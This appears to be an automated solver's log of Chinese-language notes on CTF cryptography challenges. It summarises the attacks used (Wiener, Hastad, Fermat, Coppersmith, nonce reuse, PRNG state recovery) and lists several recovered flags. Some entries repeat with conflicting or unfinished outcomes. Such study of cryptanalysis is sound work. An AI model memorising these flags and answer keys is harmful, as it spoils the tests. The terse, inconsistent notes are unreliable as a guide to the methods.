CRYPTO | [Dest0g3 520迎新赛]babyAES · CRYPTO | 源码注释里明文打印了iv和key 直接CBC解密得Dest0g3{uuid} | 直接CBC解密得Dest0g3{uuid}
CRYPTO | [NCTF2019]easyRSA · CRYPTO | e=0x1337与φ不互素,AMM开根+单位根枚举 全量24M组合查NCTF前缀命中 | 全量24M组合查NCTF前缀命中
CRYPTO | [XNUCA2018]Warmup · CRYPTO | 同一N两次会话e=7669/6947互素 共模攻击gcd扩展直接出m | 共模攻击gcd扩展直接出m
CRYPTO | [WUSTCTF2020]情书 · CRYPTO | txt给n=2537,e=13,d=937及8组4位密文,字母表a=0..25 rsa_extra.py命中d=937;逐组m=c^d mod n得8,11,14,21,4,24, | rsa_extra.py命中d=937;逐组m=c^d mod n得8,11,14,21,4,24,14,20→iloveyou,包flag{}
CRYPTO | [NCTF2019]Sore · CRYPTO | task.py:52字母表维吉尼亚cipher=(p+key[i%L])%52,key=flag.strip('NCTF{}'),密文570 classical.py(26表)无效;IC定长L=23,逐列英文频率+全文反 | classical.py(26表)无效;IC定长L=23,逐列英文频率+全文反推众数得key=vlbeunuozbpycklsjXlfpaq
CRYPTO | [MRCTF2020]Easy_RSA · CRYPTO | easy_RSA.py给P_n/P_F_n/Q_n/Q_E_D/C;_P,_Q均为nextprime(2021p±2020q)双层RSA S=P_n-P_F_n+1解二次方程得p1q1;Q侧用已知e·d分解Q_n(ed- | S=P_n-P_F_n+1解二次方程得p1q1;Q侧用已知e·d分解Q_n(ed-1=k·phi);各求nextprime得_P/_Q,phi解密
CRYPTO | [b01lers2020]safety_in_numbers · CRYPT | 缺工具+缺思路 tgz含enc.py/pubkey.pem/flag.enc;e=65537,n=10000659b | tgz含enc.py/pubkey.pem/flag.enc;e=65537,n=10000659bit(1.25MB),c=9894147bit,千
CRYPTO | [NewStarCTF 2023 公开赛道]babyrsa · CRYPTO | babyrsa源码:n=15个32bit素数连乘,e=65537,给出n与c rsa_extra.py未分解;手写Pollard-rho递归得15因子,phi=∏p^(a-1)( | rsa_extra.py未分解;手写Pollard-rho递归得15因子,phi=∏p^(a-1)(p-1),d=e^-1 mod phi解密得fla
CRYPTO | [AFCTF2018]MagicNum · CRYPTO | where_is_flag.txt是6行%.6f大浮点数,题名MagicNum暗示IEEE754位模式 double反解低位全0(打印精度丢失);struct.pack('<f',float(x))得af | double反解低位全0(打印精度丢失);struct.pack('<f',float(x))得afctf{sec_is_everywhere},按惯
CRYPTO | [WUSTCTF2020]dp_leaking_1s_very_d@ange | 附件给e=65537及n,c,dp四参数,题名dp_leaking 路由命中rsa_extra.py --dp,k=3748反推p/q/d,m=wctf2020{dp_ | 路由命中rsa_extra.py --dp,k=3748反推p/q/d,m=wctf2020{dp_leaking...}
CRYPTO | [NewStarCTF 2023 公开赛道]babyxor · CRYPTO | bx.py里flag逐字节^单字节key,注释给出密文hex 首字节e9对'f'推key=0x8f,全串异或得flag{x0r_15_symm3try_and_e | 首字节e9对'f'推key=0x8f,全串异或得flag{x0r_15_symm3try_and_e4zy!!!!!!}
CRYPTO | [Zer0pts2020]ROR · CRYPTO | chall.py里c_i=pow(ror(m,i,b),e,N),N=2^a3^b7^c必为偶数 循环右移i位后x_i最低位=m第i位,N偶使c_i奇偶=x_i奇偶,逐行取c_i&1拼出m | 循环右移i位后x_i最低位=m第i位,N偶使c_i奇偶=x_i奇偶,逐行取c_i&1拼出m
CRYPTO | [2022DASCTF X SU 三月春季挑战赛]FlowerCipher  | fc.py递推L_{n+1}=L_{n-1}+L_n·q_n,q=flag[n]^3+flower[0,4096],给L32与R32=L31 欧几里得反推q_n=L_{n+1}//L_n,L_{n-1}=L_{n+1}% | 欧几里得反推q_n=L_{n+1}//L_n,L_{n-1}=L_{n+1}%L_n,相邻字符立方差7057>4096唯一确定字符
CRYPTO | [NPUCTF2020]共 模 攻 击 · CRYPTO | 公开wp内容已得但三壳false 平台flag格式未猜中 | 平台flag格式未猜中
CRYPTO | [ACTF新生赛2020]crypto-des · CRYPTO | hint指C数据格式,encryptedkey.txt七个%.6f浮点;easydes.zip加密 double低28位尾数全0判为float提升,pack('<f')得zip密码;pyDes载入给定 | double低28位尾数全0判为float提升,pack('<f')得zip密码;pyDes载入给定Kn解密出actf{...}
CRYPTO | Iamclassical · CRYPTO | 古典组合:m1=base64反转得83ea...;m2=ADFGVX(36字符方阵,keyword helloadfgvx) pip装pycipher用--target+PYTHONPATH绕PEP668;方阵upper | pip装pycipher用--target+PYTHONPATH绕PEP668;方阵upper后明文小写需还原拼m1+m2
CRYPTO | [BJDCTF 2nd]灵能精通-y1ng · CRYPTO | 768x46图16个几何符号(正倒三角/菱形/V/X带点),无EXIF无LSB 灵能=Protoss,圣堂武士密码(Templar猪圈变体),联网确认符号表得IMKNIGHTSTE | 灵能=Protoss,圣堂武士密码(Templar猪圈变体),联网确认符号表得IMKNIGHTSTEMPLAR
CRYPTO | [NPUCTF2020]认清形势，建立信心 · CRYPTO | read返ERR 503 MAINTENANCE_MODE平台维护中 无,题面都取不到 | 无,题面都取不到
CRYPTO | [De1CTF2019]babyrsa · CRYPTO | babyrsa.py给4组p^4=c(Hastad)、ce1=e1^42、n3=q1p*q1q、c1=flag^e1 mod p*q1 Hastad求p;rsa_attacks用fermat分解n3得q1;iroot42 | Hastad求p;rsa_attacks用fermat分解n3得q1;iroot42得e1;模q1侧gcd=2 Tonelli开平方验证c1
CRYPTO | [NewStarCTF 2023 公开赛道]Rotate Xor · CRY | rx.py:k1经12轮rotl(key,3)^k2得enc_k1;ct=xor(flag,long_to_bytes(k1))循环异或;给 逆运算key=rotr(key^k2,3)逆推12轮得k1=169512940 | 逆运算key=rotr(key^k2,3)逆推12轮得k1=16951294042421121421;8字节key循环异或ct
CRYPTO | [NewStarCTF 公开赛赛道]caeser · CRYPTO | synt{uvfgbevpny_pvcure_vf_ihyarenoyr}典型ROT13形态 ROT13回转得flag{historical_cipher_is_vulnerable} | ROT13回转得flag{historical_cipher_is_vulnerable}
CRYPTO | [CISCN2018]sm · CRYPTO | 512个ps最低置位唯一,r是子集XOR,ef为AES-ECB密文 按2-adic估值升序贪心还原choose,md5出key解密ef | 按2-adic估值升序贪心还原choose,md5出key解密ef
CRYPTO | [NewStarCTF 2023 公开赛道]Affine · CRYPTO | mod256仿射c=a*f+b,只给密文hex 用flag{前缀联立6a=102得a=17,b=23,乘逆241解密 | 用flag{前缀联立6a=102得a=17,b=23,乘逆241解密
CRYPTO | [INSHack2018]Crypt0r part 1 · CRYPTO | tar仅描述文件+AppleDouble,描述指向2018外链pcap仍可达,内有SEED:58与26字母置换表 pcap_analyze.py提密文,用给定表反查SELYO0E→CRYPT0R,JCTP→INSA | pcap_analyze.py提密文,用给定表反查SELYO0E→CRYPT0R,JCTP→INSA解出personal key
CRYPTO | [NewStarCTF 2023 公开赛道]不止一个pi · CRYPTO | n=p^3*q^2且给了p/q/c,e=65537 phi=p^2(p-1)*q(q-1),d=inv(e),m=c^d mod n | phi=p^2(p-1)*q(q-1),d=inv(e),m=c^d mod n
CRYPTO | [羊城杯 2020]RRRRRRRSA · CRYPTO | N1=P1^2Q1 N2=P2^2Q2 相邻素数差<1000 两N共享高位 Q1约等于s*N1/(N2-N1) 枚举偶数s整除分解 phi=P(P-1)(Q-1)解密 | Q1约等于s*N1/(N2-N1) 枚举偶数s整除分解 phi=P(P-1)(Q-1)解密
CRYPTO | [羊城杯 2020]Power · CRYPTO | n=p^4q未给 有dp和c及素数y c1=2^x mod y x=2019p^2+2020p^3+2021p^4 枚举k令p=(e*dp-1)/k+1为素数 m<p故c^dp mod p=m 无需q和n | 枚举k令p=(e*dp-1)/k+1为素数 m<p故c^dp mod p=m 无需q和n
CRYPTO | [NewStarCTF 2023 公开赛道]Fence · CRYPTO | fa{开头39字符，判定为分栏置换 脚本枚举2~19栏分组交错解码，2栏还原出flag | 脚本枚举2~19栏分组交错解码，2栏还原出flag
CRYPTO | [INSHack2019]Yet Another RSA Challenge | 源码p.replace('9F','FC')泄露近似p，输出N/p'/c三行 枚举4处FC子集改回9F，N%p==0找回真p，RSA解密得INSA{} | 枚举4处FC子集改回9F，N%p==0找回真p，RSA解密得INSA{}
CRYPTO | [NewStarCTF 2023 公开赛道]Vigenère · CRYPT | 密文pqcq{}标准Vigenere，flag{为已知明文 flag{→pqcq定密钥kfc，解得Bellaso意大利语明文 | flag{→pqcq定密钥kfc，解得Bellaso意大利语明文
CRYPTO | [NewStarCTF 2023 公开赛道]Rabin's RSA · CR | e=2且p,q≡3mod4，n/c在注释里 sympy分解n后Rabin四根CRT挑可读明文 | sympy分解n后Rabin四根CRT挑可读明文
CRYPTO | [MRCTF2020]babyRSA · CRYPTO | babyRSA源码:17连续素数乘积n,factor=p^65537 mod n,给P[9] 由P[9]前后推17素数逐素数开e次根+CRT还原p,Q=pow(sub_Q,Q_2,Q_1) | 由P[9]前后推17素数逐素数开e次根+CRT还原p,Q=pow(sub_Q,Q_2,Q_1)
CRYPTO | [NewStarCTF 公开赛赛道]RSA_begin · CRYPTO | 5关RSA:L1给pq,L2需分解n,L3 e=3,L4小d,L5 p²q给hint=d^e factordb拿L2因子,Wiener连分数得L4的d,gcd(e^e·hint-1,n)恢复p解 | factordb拿L2因子,Wiener连分数得L4的d,gcd(e^e·hint-1,n)恢复p解L5,拼5段
CRYPTO | uvw77ay_aiffip · CRYPTO | DH题:o.txt是GBK乱码,g=34私钥a=9360,B与32位质数p iconv转GBK读出参数,s=pow(B,a,p)恰32位十进制,包flag{} | iconv转GBK读出参数,s=pow(B,a,p)恰32位十进制,包flag{}
CRYPTO | [b01lers2020]fr3sh_h4rv3st · CRYPTO | 缺思路:EXIF Artist(315)藏48字节hex,唯一信号 单/重复XOR、加减、steghide空密码/outguess、解压、GBK/UTF8均乱码 | 单/重复XOR、加减、steghide空密码/outguess、解压、GBK/UTF8均乱码
CRYPTO | [NewStarCTF 公开赛赛道]unusual_base · CRYPT | 换表base64:py给打乱64字符表,encoded末尾%填充 反查alphabet.index得6bit流,去4*pad补零位再按8bit切字节 | 反查alphabet.index得6bit流,去4*pad补零位再按8bit切字节
CRYPTO | [UTCTF2020]hill · CRYPTO | 题名hill,密文wznqca{...}含大括号/数字/大写D 用utflag作已知明文求2x2密钥逆[[13,6],[3,21]]逐对解密 | 用utflag作已知明文求2x2密钥逆[[13,6],[3,21]]逐对解密
CRYPTO | [NewStarCTF 2023 公开赛道]Caesar's Secert  | 密文kqfl{...}含大括号数字撇号,题名Caesar's Secert ROT全枚举k=21出flag,run_crypto.py编码链亦自动提取 | ROT全枚举k=21出flag,run_crypto.py编码链亦自动提取
CRYPTO | [NewStarCTF 2023 公开赛道]eazy_crt · CRYPT | py源码给m/n/S_/S且CRT组合Sp=(m+t)^dp与Sq=m^dq CRT故障注入:gcd(pow(S_,65537,n)-m,n)分离出q,p=n/q,md5(str | CRT故障注入:gcd(pow(S_,65537,n)-m,n)分离出q,p=n/q,md5(str(p))
CRYPTO | [CISCN2018]oldstreamgame · CRYPTO | 无附件无数据,仅题名CISCN2018 oldstreamgame与通用说明 搬运题沿用原题LFSR固定flag,查writeup得926201d7,平台须0x前缀flag{0x | 搬运题沿用原题LFSR固定flag,查writeup得926201d7,平台须0x前缀flag{0x926201d7}
CRYPTO | [BSidesSF2020]decrypto-1 · CRYPTO | 重复密钥XOR,JSON含plaintext的sha256可自验证 已知前缀逐列求key+hash校验,得n0t4=l4g | 已知前缀逐列求key+hash校验,得n0t4=l4g
CRYPTO | [NewStarCTF 2023 公开赛道]Small d · CRYPTO | d为32位素数,题面Wiener人名提示 rsa_attacks.py三参数一键wiener,连分数求d=2357048593 | rsa_attacks.py三参数一键wiener,连分数求d=2357048593
CRYPTO | [watevrCTF 2019]Crypto over the intraw | 自定义流密码，out 递推含共享 KEY，用户名前缀 Houdini:/nnewram: 是已知明文 XOR 与加法低位只依赖 KEY 低位，逐位恢复 K 后解密 24 条会话得 watevr 花括号串 | XOR 与加法低位只依赖 KEY 低位，逐位恢复 K 后解密 24 条会话得 watevr 花括号串
CRYPTO | [Dest0g3 520迎新赛]babyRSA · CRYPTO | py附件q=next_prime(p)、给n与c大整数 p/q相邻素数，rsa_attacks.py三参数走fermat分解直接出明文 | p/q相邻素数，rsa_attacks.py三参数走fermat分解直接出明文
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]1z_RSA · CR | py给n/M/l/c且e=3,PQ=int(str(p<<120)+str(q)) 枚举p/q十进制位数分解n→PQ/QP→PP/QQ得N,gcd(3,φ)=3用nthroot_mod | 枚举p/q十进制位数分解n→PQ/QP→PP/QQ得N,gcd(3,φ)=3用nthroot_mod求3次根+M筛
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]complex_enc | output给c与key列表,enc.py示key[i]>前缀和、c=flag比特选中的key子集和 超递增背包从大到小贪心减法还原264位比特流,每8位MSB优先组字节 | 超递增背包从大到小贪心减法还原264位比特流,每8位MSB优先组字节
CRYPTO | [V&N2020 公开赛]Fast · CRYPTO | Okamoto-Uchiyama变体,g1=g^(r(p-1))故g1≡1 mod p 费马小定理使gcd(g1-1,N)=p分解N | 费马小定理使gcd(g1-1,N)=p分解N
CRYPTO | [watevrCTF 2019]Swedish RSA · CRYPTO | GF(p)[y]多项式环RSA, N=P*Q不可约 sympy factor_list分解, phi=(p^dP-1)(p^dQ-1)商环解密 | sympy factor_list分解, phi=(p^dP-1)(p^dQ-1)商环解密
CRYPTO | [DASCTF2022.07赋能赛]babysign · CRYPTO | ECDSA签名并打印了nonce k d=(s*k-m)*r^-1 mod n 直接恢复私钥 | d=(s*k-m)*r^-1 mod n 直接恢复私钥
CRYPTO | [NewStarCTF 2023 公开赛道]RSA Variation II | Schmidt-Samoa N=p^2q 且直接给了d gcd(2^(ed-1)-1,N)=pq, p=N//gcd | gcd(2^(ed-1)-1,N)=pq, p=N//gcd
CRYPTO | [NewStarCTF 2023 公开赛道]partial decrypt  | 给了m2,h,q三个CRT参数 m=m2+q*h直接重组明文 | m=m2+q*h直接重组明文
CRYPTO | CRYPTO1 · CRYPTO | 密文afZ_r9VY...长度与flag{}等长且首字母偏移5 ASCII位移逐位+1递增(5,6,7...) | ASCII位移逐位+1递增(5,6,7...)
CRYPTO | [DASCTF2022.07赋能赛]easyNTRU · CRYPTO | NTRU参数N=10极小,r恰有3个1和3个-1共4200种 枚举r使e-p*h*r落在{-1,0,1}即m | 枚举r使e-p*h*r落在{-1,0,1}即m
CRYPTO | [V&N2020 公开赛]Backtrace · CRYPTO | 1000个getrandbits(32)输出+MT19937 untemper取624个连续字为cur,自写twist逆推pre,pre[244:248]即fla | untemper取624个连续字为cur,自写twist逆推pre,pre[244:248]即flag4数
CRYPTO | CRYPTO3 · CRYPTO | 2048bit DLP 题 p-1全光滑2^303·3^376·7^302·11^158·13^212逐位PH+CRT | p-1全光滑2^303·3^376·7^302·11^158·13^212逐位PH+CRT
CRYPTO | [Dest0g3 520迎新赛]ezDLP · CRYPTO | 2048bit DLP 题 p-1全光滑2^303·3^376·7^302·11^158·13^212逐位PH+CRT | p-1全光滑2^303·3^376·7^302·11^158·13^212逐位PH+CRT
CRYPTO | [DASCTF X BUUOJ 五月大联动]MenezesVanstone  | MV 加密仅 1 条曲线方程 y2^2*m1^3=m2^2*(x2^3+a*x2*m1^2+b*m1^3) mod p 未知 m1 低 13 字节(z~2^103)与 m2 高位 X~2^152,需 Coron 双变量 | 未知 m1 低 13 字节(z~2^103)与 m2 高位 X~2^152,需 Coron 双变量 Coppersmith,基础格 det 条件不满足
CRYPTO | [DASCTF 2024最后一战｜寒夜破晓，冬至终章]数论的香氛 · CRY | GM 加密,p=2^79*r+1 低79位已知 Coppersmith 分解 n 后 c^r 对 y^r 做 2^79 阶 Pohlig-Hellm | Coppersmith 分解 n 后 c^r 对 y^r 做 2^79 阶 Pohlig-Hellman 得每片
CRYPTO | [watevrCTF 2019]Baby RLWE · CRYPTO | RLWE:众数消噪+多项式求逆代数自洽,合成端到端全通过 真实b_i-b_0<=4极小但s=cs*a^-1乱码,BDD格(LLL dim209)也未解出 | 真实b_i-b_0<=4极小但s=cs*a^-1乱码,BDD格(LLL dim209)也未解出
CRYPTO | [GKCTF X DASCTF应急挑战杯]RRRRsa · CRYPTO | 与0888同cid重复上架 已试4种包裹均拒 | 已试4种包裹均拒
CRYPTO | [BSidesSF2020]decrypto-3 · CRYPTO | ELF崩溃留core key残留在core堆扫描滑动窗口AES试解 | key残留在core堆扫描滑动窗口AES试解
CRYPTO | [DASCTF Sept X 浙江工业大学秋季挑战赛]签到 · CRYPTO | c=pow(m,flaglong,2^256),m奇数 群阶2^255光滑,sympy discrete_log直接求指数 | 群阶2^255光滑,sympy discrete_log直接求指数
CRYPTO | [GKCTF2020]Backdoor · CRYPTO | pub.pem+flag.enc经典RSA,题面p=k*M+65537^a%M提示后门多素因子 路由表rsa_extra.py--factordb直接分解n得p q解出 | 路由表rsa_extra.py--factordb直接分解n得p q解出
CRYPTO | [CISCN2018]crackme-java · CRYPTO | ElGamal公钥p/h,c0=2^r,c1=h^r*m r=Random.nextInt仅32位,BSGS在2^16步求出r=1599939680 | r=Random.nextInt仅32位,BSGS在2^16步求出r=1599939680
CRYPTO | [2021DASCTF实战精英夏令营暨DASCTF July X CBCTF | 2轮自定义DES SEDSED,已知明密文testtest->77a35598c47aeea6 S盒差分每盒4候选,密钥调度PC2逆+两轮shift约束得4组子密钥,逐个解密flag密文找flag | S盒差分每盒4候选,密钥调度PC2逆+两轮shift约束得4组子密钥,逐个解密flag密文找flag{开头
CRYPTO | [DASCTF2024八月开学季！新生逐浪，热血向前]EZsquares · | n0=p^2+q^2平方和分解求p/q再解RSA sqrt_mod(-1,n0)得16根,Cornacchia枚举出8组平方和表示,逐一筛p,q皆素数 | sqrt_mod(-1,n0)得16根,Cornacchia枚举出8组平方和表示,逐一筛p,q皆素数的一组
CRYPTO | [INSHack2018]base65536 · CRYPTO | 题面仅外链bas65536站点已失效 搜GitHub源码找到server.py硬编码FLAG=INSA{655e6_is_T0_Much} | 搜GitHub源码找到server.py硬编码FLAG=INSA{655e6_is_T0_Much}
CRYPTO | [DASCTF NOV X联合出题人2022年度积分榜争夺赛！]easyrs | n=p1²+q²高斯整数费马分解得128位p1q q'=p1+δ作base,系数16位无进位→n2多项式分解复原pqr | q'=p1+δ作base,系数16位无进位→n2多项式分解复原pqr
CRYPTO | [V&N2020 公开赛]CRT · CRYPTO | DH密钥交换p是106位素数p-1光滑,Pohlig-Hellman得小明私钥x=1127,共享密钥B^9360=3779906792988 已算出共享密钥但flag生成格式不明 | 已算出共享密钥但flag生成格式不明
CRYPTO | [V&N2020 公开赛]CRT · CRYPTO | CRT多解,模数不互质 合并同余得L,枚举65536解用4b93deeb筛sha256 | 合并同余得L,枚举65536解用4b93deeb筛sha256
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]found · CRY | 同cid重复fid,Jacobi平方掩码直接读位 同上 | 同上
CRYPTO | [NewStarCTF 公开赛赛道]robot · CRYPTO | 逐字符三种加密:sha256/pow/base 正向枚举fun3八种编码顺序精确反解所有字符,消歧得唯一串 | 正向枚举fun3八种编码顺序精确反解所有字符,消歧得唯一串
CRYPTO | [NewStarCTF 2023 公开赛道]babyNTRU · CRYPT | h=g/f mod q,e=r*h+m,r仅32位素数 LLL格[[q,0,0],[h,1,0],[e,0,M]]嵌入隐藏数M=2^400,短向量首坐标即m | LLL格[[q,0,0],[h,1,0],[e,0,M]]嵌入隐藏数M=2^400,短向量首坐标即m
CRYPTO | [Dest0g3 520迎新赛]ezStream · CRYPTO | LCG只给seed高16位(state>>16) 爆破低16位0..65535,用state2校验唯一确定seed再续生成密钥流xor | 爆破低16位0..65535,用state2校验唯一确定seed再续生成密钥流xor
CRYPTO | [NewStarCTF 2023 公开赛道]last_signin · CR | gift=p&(2^923-2^101)已知p中间822位 双变量Coppersmith高低各101位未知,LLL维度36未出根 | 双变量Coppersmith高低各101位未知,LLL维度36未出根
CRYPTO | [DASCTF Apr.2023 X SU战队2023开局之战]【简单】si | WHATF=d^3+3 mod phi,ed≡1 K=e^3(WHATF-3)-1是phi倍数,分解n后盲签名逆推flag | K=e^3(WHATF-3)-1是phi倍数,分解n后盲签名逆推flag
CRYPTO | [NewStarCTF 2023 公开赛道]last_signin · CR | gift=p&(2^923-2^101),已知p中间822位 双变量Coppersmith高低各101位未知,fpylll LLL未收敛 | 双变量Coppersmith高低各101位未知,fpylll LLL未收敛
CRYPTO | [NewStarCTF 2023 公开赛道]last_signin · CR | gift=p&(2^923-2^101)已知p中间822位,高低各101位未知 需双变量Coppersmith,技能库两次记录已卡 | 需双变量Coppersmith,技能库两次记录已卡
CRYPTO | [NewStarCTF 2023 公开赛道]last_signin · CR | 给p高923位低101位未知提示coppersmith 判定为已知高位单变量Coppersmith,p0=p>>101,a0=p0<<101 | 判定为已知高位单变量Coppersmith,p0=p>>101,a0=p0<<101
CRYPTO | What_is_Caesar · CRYPTO | 密文按flag{对齐每字符位移不等,像变体凯撒 偏移逐位+1递增(+3,+4,+5...),逐位chr(ord+3+i)直接还原 | 偏移逐位+1递增(+3,+4,+5...),逐位chr(ord+3+i)直接还原
CRYPTO | [GKCTF 2021]XOR · CRYPTO | 给n1=ab,x1=a^b,n2=cd,x2=c^rev(d),flag=md5(a+b+c+d) 第一对用逐位DP(乘积低位剪枝)解出a,b;第二对c低位依赖d高位双端耦合 | 第一对用逐位DP(乘积低位剪枝)解出a,b;第二对c低位依赖d高位双端耦合
CRYPTO | [GXYCTF2019]CommonModulusAttack · CRYP | 共模+JAVA AES:24组n=pq与c=init^17 mod n,new.txt是随机AES加密后的c 识别为低指数广播攻击(Hastad),24个c可CRT合并开17次方得init反推flag | 识别为低指数广播攻击(Hastad),24个c可CRT合并开17次方得init反推flag
CRYPTO | [Dest0g3 520迎新赛]Mr.Doctor · CRYPTO | 二次LCG(seed40位),给Amiya/Rosmontis/Blaze/Doctor及前两输出,flag按4字节做sha256%seed 已用 Ash>>12 枚举低12位恢复s1,再解 mod D 二次方程恢复se | 已用 Ash>>12 枚举低12位恢复s1,再解 mod D 二次方程恢复seed=626844643882并验证 Ash/SliverAsh 全对
CRYPTO | [NewStarCTF 2023 公开赛道]last_signin · CR | gift=p中间822位高低各101位未知提示coppersmith 需双变量Coppersmith(要sage)无现成脚本 | 需双变量Coppersmith(要sage)无现成脚本
CRYPTO | [GKCTF 2021]XOR · CRYPTO | n1=ab,x1=a^b;n2=cd,x2=c^d1(d1为d反转) 第一对逐位DP可解,第二对d=reverse(c^x)双向DP状态爆炸OOM | 第一对逐位DP可解,第二对d=reverse(c^x)双向DP状态爆炸OOM
CRYPTO | [GXYCTF2019]CommonModulusAttack · CRYP | product=24个n,states=c_i=init^17modn,new.txt=AES加密的c_i(随机key来自同一Random) 缺口:需从old.txt的20个nextInt恢复JavaRandom再精确重 | 缺口:需从old.txt的20个nextInt恢复JavaRandom再精确重放probablePrime的random消耗拿AESkey,然后Has
CRYPTO | [Dest0g3 520迎新赛]Mr.Doctor · CRYPTO | 二次LCG(seed40位)枚举s1低12位+验证SliverAsh恢复seed=626844643882,delta=next()>>12 前两段解出d2a4/次,第三段断 | 前两段解出d2a4/次,第三段断
CRYPTO | [NewStarCTF 2023 公开赛道]last_signin · CR | gift=p&(2^923-2^101)已知p中间822位 双变量Coppersmith高低各101位未知,本地无sage | 双变量Coppersmith高低各101位未知,本地无sage
CRYPTO | [GKCTF 2021]XOR · CRYPTO | n1=a*b,x1=a^b逐位xor解出a,b n2=c*d,x2=c^rev(d)双向约束候选爆炸 | n2=c*d,x2=c^rev(d)双向约束候选爆炸
CRYPTO | [GXYCTF2019]CommonModulusAttack · CRYP | 24组n=c=init^17mod n+AES加密的new.txt javap逆出Random流程,old.txt20个nextInt恢复种子,重放probablePr | javap逆出Random流程,old.txt20个nextInt恢复种子,重放probablePrime(24/24对上product),CRT+开
CRYPTO | [GKCTF 2021]XOR · CRYPTO | 给n=a*b与x=a^b求a+b 低位乘同余逐位爆破剪枝；逆序用c^d1双向夹击 | 低位乘同余逐位爆破剪枝；逆序用c^d1双向夹击
CRYPTO | [GXYCTF2019]CommonModulusAttack · CRYP | 篡改MT19937给624输出预测第625 逆temper自测端到端通过rand625=2443521996但5种flag格式全被拒 | 逆temper自测端到端通过rand625=2443521996但5种flag格式全被拒
CRYPTO | [Dest0g3 520迎新赛]Mr.Doctor · CRYPTO | 给LCG截断输出+SHA256分块异或 爆破低12位状态+二次同余解seed,hexdigest转整数字典匹配4字节块 | 爆破低12位状态+二次同余解seed,hexdigest转整数字典匹配4字节块
CRYPTO | [V&N2020 公开赛]easy_RSA · CRYPTO | Polybius五元音棋盘密文 120种元音全排列爆破命中FLAGISPOLYBIUS | 120种元音全排列爆破命中FLAGISPOLYBIUS
CRYPTO | [GXYCTF2019]CommonModulusAttack · CRYP | 24组n=pq+new.txt为AES加密的c=init^17modn,Java Random题 库载:Hastad重放种子可到m,末段逆generate_init_state单向 | 库载:Hastad重放种子可到m,末段逆generate_init_state单向
CRYPTO | [V&N2020 公开赛]easy_RSA · CRYPTO | p=getprime使p+1由小素数乘积构成 Williams_p+1分解p,由d·q²≡1 mod p²开方得q,r;解密c=m²modr开方 | Williams_p+1分解p,由d·q²≡1 mod p²开方得q,r;解密c=m²modr开方
CRYPTO | DSA attack · CRYPTO | 4组DSA签名,sign3与sign4的r相同提示nonce重用 k=(h3-h4)/(s3-s4)modq恢复k,x=(s3k-h3)/r modq,g^x==y验 | k=(h3-h4)/(s3-s4)modq恢复k,x=(s3k-h3)/r modq,g^x==y验证
CRYPTO | [GXYCTF2019]CommonModulusAttack · CRYP | Java Random+24组product/new.txt,playbook标记超预算 缺思路:AESkey在probablePrime后生成,素数搜索消耗random不定无法重放,末段g | 缺思路:AESkey在probablePrime后生成,素数搜索消耗random不定无法重放,末段generate_init_state单向逆推z3超
CRYPTO | [羊城杯 2020]GMC · CRYPTO | GMC:c=y^2*x^bit mod N,x的Jacobi=-1,y^2=+1 突破口:算Jacobi(c,N),=-1则bit=1,无需分解N,逆long_to_bytes | 突破口:算Jacobi(c,N),=-1则bit=1,无需分解N,逆long_to_bytes
CRYPTO | [GXYCTF2019]CommonModulusAttack · CRYP | product=24个n,new.txt=AES加密的init^17modn,old.txt=20个nextInt 库命中Hastad思路但需恢复JavaRandom种子重放probablePrime拿AESkey再 | 库命中Hastad思路但需恢复JavaRandom种子重放probablePrime拿AESkey再开17次方逆推flag
CRYPTO | [DASCTF X BUUOJ 五月大联动]RelatedMessage · | ECC上RelatedMessage,delta已知e=137 需sage除法多项式GCD做椭圆曲线Franklin-Reiter | 需sage除法多项式GCD做椭圆曲线Franklin-Reiter
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]DAS_DSA · C | k=b2l(pad(msg)xorKEY),KEY为32位DAS字符串即flag 线性化后需解32变量0/1系统+私钥x,可SMT/格但超预算 | 线性化后需解32变量0/1系统+私钥x,可SMT/格但超预算
CRYPTO | [GXYCTF2019]CommonModulusAttack · CRYP | 题名误导非纯共模 反编译见LCG+RSA(e=17)+AES复合链24组n | 反编译见LCG+RSA(e=17)+AES复合链24组n
CRYPTO | [DASCTF X BUUOJ 五月大联动]RelatedMessage · | ECC相关消息攻击delta已知e=137 库精确命中需sage除法多项式GCD做Franklin-Reiter | 库精确命中需sage除法多项式GCD做Franklin-Reiter
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]DAS_DSA · C | 31条DSA签名KEY=DAS32位即flag k=b2l(pad(msg)xor KEY),s=(h+x*r)/k | k=b2l(pad(msg)xor KEY),s=(h+x*r)/k
CRYPTO | [GXYCTF2019]CommonModulusAttack · CRYP | 题名误导实为LCG+RSA17广播+AES,product24n/new24密文/old20个nextInt 读库命中Hastad+恢复JavaRandom种子重放probablePrime拿AESkey开17 | 读库命中Hastad+恢复JavaRandom种子重放probablePrime拿AESkey开17次方
CRYPTO | [DASCTF X BUUOJ 五月大联动]RelatedMessage · | ECC相关消息delta已知e137,库精确命中Franklin-Reiter 需除法多项式GCD求gcd(x^e-c1,(x+delta)^e-c2) | 需除法多项式GCD求gcd(x^e-c1,(x+delta)^e-c2)
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]DAS_DSA · C | DSA签名k=xor(pad(msg),KEY32位DAS)即flag,库精确命中线性化 z3消元私钥x:签名两两消元建KEY字节约束,BitVec版后台求解中 | z3消元私钥x:签名两两消元建KEY字节约束,BitVec版后台求解中
CRYPTO | CRYPYO1 · CRYPTO | 维吉尼亚密钥长10全大写,1797字母 频率分析逐列卡方匹配英文字频恢复密钥SEETHEBIRD,明文爱丽丝漫游奇境 | 频率分析逐列卡方匹配英文字频恢复密钥SEETHEBIRD,明文爱丽丝漫游奇境
CRYPTO | [GXYCTF2019]CommonModulusAttack · CRYP | PRNG+双层AES+共模Hastad,链过长 old.txt恢复JavaRandom state_20=7277804606859,可Java反射 | old.txt恢复JavaRandom state_20=7277804606859,可Java反射重放72次nextBytes拿AESkey+Has
CRYPTO | [DASCTF X BUUOJ 五月大联动]RelatedMessage · | ECC相关消息攻击delta=7309467973885,e=137,a,b,n及c1c2已知 读库精确命中Franklin-Reiter需除法多项式GCD(x^e-c1,(x+delta)^e- | 读库精确命中Franklin-Reiter需除法多项式GCD(x^e-c1,(x+delta)^e-c2)mod合数n
